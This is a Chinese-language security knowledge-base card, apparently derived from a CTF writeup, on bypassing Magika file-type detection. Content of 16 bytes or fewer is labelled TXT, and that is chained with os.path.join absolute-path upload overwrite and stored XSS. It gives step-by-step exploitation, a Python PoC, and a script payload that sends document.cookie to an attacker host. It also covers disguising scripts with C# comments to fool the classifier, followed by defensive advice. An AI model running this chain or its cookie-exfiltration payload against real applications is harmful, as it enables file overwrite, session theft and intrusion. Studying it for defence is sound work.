---
id: web-generic-file-upload-magika-short-bytes-txt-bypass-absolute-path
title: Magika 文件类型检测的短样本回退：≤16 字节判为 TXT 绕过扩展名黑名单，配合绝对路径/穿越上传覆盖状态文件
type: scenario
domain: web
path: web/generic/file-upload
technique: magika-min-file-size-txt-fallback-upload-blacklist-bypass
tags:
- file-upload
- file-type-detection
- magika
- machine-learning
- blacklist-bypass
- path-traversal
- flask
- xss
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1168
  verified_at: '2026-12-13T15:34:53+08:00'
  notes: 已对照原文全文与图片12-16核对：identify_bytes 链路在 len<=min_file_size_for_dl(16) 时走 few_bytes 回退，UTF-8 可解码判 TXT 否则 UNKNOWN（图13/14），短 JSON 14 字节绕过黑名单，os.path.join 绝对路径覆盖 check/vip.json，XSS 偷 bot cookie；已把卡内 15 字节修正为 14 字节。dedup 与 user.ini 等上传卡非同链。未对真实目标复现。
url: /docs/web/generic/file-upload/web-generic-file-upload-magika-short-bytes-txt-bypass-absolute-path/
draft: false
kb_aliases:
- Magika 短内容绕过
- min_file_size_for_dl 16
- _get_ct_label_from_few_bytes
- AI 文件类型识别绕过
- os.path.join 绝对路径覆盖
- 上传覆盖 vip.json
---

## 一句话结论

Google Magika 的 Python 实现在内容长度不超过 `min_file_size_for_dl`（原文模型配置为 16 字节）时不做深度学习分类，而是直接回退为“可解码 UTF-8 即 TXT、否则 UNKNOWN”；因此把恶意内容压到 ≤16 字节即可绕过只拦截 `json/py/sh/html` 等标签的黑名单，再结合 `os.path.join` 对绝对路径的拼接缺陷（或 `../` 穿越）把内容写到目标目录，覆盖应用状态文件；随后上传一段被分类为非黑名单标签的 XSS 内容，诱导 bot 访问即可窃取 cookie。

## 原理

- **Magika 的短样本分支**：`identify_bytes()` → `_get_result_from_bytes()` → `_get_result_or_features_from_bytes()` 判断：
  ```python
  if len(content) == 0: ... EMPTY
  elif len(content) <= self._model_config.min_file_size_for_dl:
      result = self._get_result_from_few_bytes(content)
  ```
  `min_file_size_for_dl` 从模型配置文件读取（原文该文件内容为 16）。`_get_ct_label_from_few_bytes` 只做 `content.decode("utf-8")`，成功返回 `TXT`，失败返回 `UNKNOWN`，不进入模型推理。
- **黑名单只覆盖部分标签**：应用写的 `isSecure(file_type)` 仅拒绝 `["json",'py','sh',"html"]`。短 JSON `{"isSVIP":"1"}` 只有 14 字节，被判定为 `TXT`，因此通过；它实际仍是合法 JSON，写入磁盘后会被正常解析。
- **路径拼接缺陷**：`file = os.path.join(USER_FOLDER, name)`，当 `name` 以 `/` 开头（绝对路径）时 `os.path.join` 丢弃前缀，直接写到攻击者指定路径；即使应用意图限定在 `public/user/`，也可借此覆盖 `/app/check/vip.json` 这类状态文件。部分解答用 `../../check/vip.json` 达到同样效果。
- **状态文件覆盖改变业务判断**：另一个路由读取 `check/vip.json`，`ast.literal_eval(json.loads(content)["isSVIP"])` 得到 `"1"`（真值），把 bot 眼中的用户升级为 VIP，从而进入后续访问流程。
- **XSS 窃取 bot cookie**：应用允许上传内容写入静态目录，bot 会携带 flag cookie 访问 `share?file=<上传文件>`；上传的 `<script>fetch("http://vps/?flag="+document.cookie)</script>` 被 Magika 判为非黑名单标签，访问时执行并把 cookie 外带。另一解法用大量 C# 注释做“多语言伪装”，让模型把包含 script 的内容识别为 C#，同样绕过黑名单。
- **为什么这是检测层问题而非上传层问题**：扩展名/内容类型检查建立在“分类器结论可信”的假设上；短样本走启发式回退、深度学习模型可被对抗样本误导，两者都让“危险内容”获得安全标签。

## 触发条件

- 应用使用 Magika（或类似内容分类器）做文件类型白/黑名单，且黑名单只覆盖部分类别。
- Magika 版本存在短样本回退逻辑（原文 `min_file_size_for_dl=16`），攻击者能把恶意内容压缩到阈值以内，或能构造对抗内容改变分类结果。
- 上传文件名可控且直接参与 `os.path.join`/路径拼接，未做 basename 与相对路径校验（绝对路径或 `../`）。
- 存在依赖被覆盖文件的业务逻辑（如 VIP 状态判断）与访问上传内容的 bot/管理员（携带敏感 cookie）。
- 静态目录允许上传的内容被浏览器按 HTML/JS 解析。

## 利用步骤

1. 确认分类器与黑名单：请求上传接口，观察被拒绝/放行的类型标签；本地用同版本 Magika 验证 `{"isSVIP":"1"}` 等短内容返回 `TXT`。
2. 计算短 payload：把状态文件内容压到 ≤16 字节（如 `{"isSVIP":"1"}` 共 14 字节），确保 UTF-8 可解码。
3. 用绝对路径文件名覆盖状态文件：`POST /upload`，`name=/app/check/vip.json`，`content={"isSVIP":"1"}`。
4. 上传 XSS 内容：`name=/app/public/test.html`，`content=<script>fetch("http://vps/?flag="+document.cookie)</script>`；确认分类标签不在黑名单（必要时用 C# 注释多语言伪装）。
5. 触发 bot：`GET /visit?link=test.html`，bot 判定 VIP 后携带 flag cookie 访问静态页，脚本把 `document.cookie` 外带到 VPS。
6. 读取 VPS 日志中的 flag。

## PoC

```python
import requests, magika
mg = magika.Magika()
url = "http://target:5050/"
D = ["json", "py", "sh", "html"]

vip = '{"isSVIP":"1"}'                      # 14 bytes -> Magika TXT
assert mg.identify_bytes(vip.encode()).output.ct_label not in D
requests.post(url + "upload", data={"content": vip, "name": "/app/check/vip.json"})

xss = '<script>fetch("https://vps/?flag="+document.cookie)</script>'
assert mg.identify_bytes(xss.encode()).output.ct_label not in D
requests.post(url + "upload", data={"content": xss, "name": "/app/public/test.html"})

requests.get(url + "visit?link=test.html")
```

未在本机对真实目标复现；原文给出官方解答脚本与 VIP 覆盖思路。

## 变体与关联

- **对抗样本伪装**：用 `using System`、`/// <summary>` 等 C# 注释包裹 JavaScript，让模型输出 `csharp`（不在黑名单）而浏览器仍执行 script；适用于内容超过 16 字节、无法走短样本回退的场景。
- **其他回退标签**：不可解码的短内容返回 `UNKNOWN`，若黑名单同样未覆盖也可通过。
- **相关**：基于扩展名/Content-Type 的上传绕过、`os.path.join` 绝对路径覆盖配置、静态目录存储型 XSS 偷 bot cookie，都属于同类组合链。

## 检测与防御

- 上传路径：`os.path.basename(name)` 后再拼接，禁止绝对路径与 `..`；写入目录与静态目录分离，状态文件不可由上传接口覆盖。
- 类型判断：不要只依赖分类器标签，结合扩展名、Content-Type、魔数（magic bytes）白名单；对短内容强制执行最小长度或拒绝无法推理的样本。
- 业务：VIP 等状态不应存放在可被上传覆盖的 JSON 文件里；bot cookie 加 `HttpOnly`、`SameSite`，并限制 bot 可访问的域/路径。
- 检测：上传请求中出现绝对路径/`../` 文件名、`application/json` 内容被判为 TXT、静态目录出现含 `<script>` 的新文件、bot 访问序列中出现外带请求。
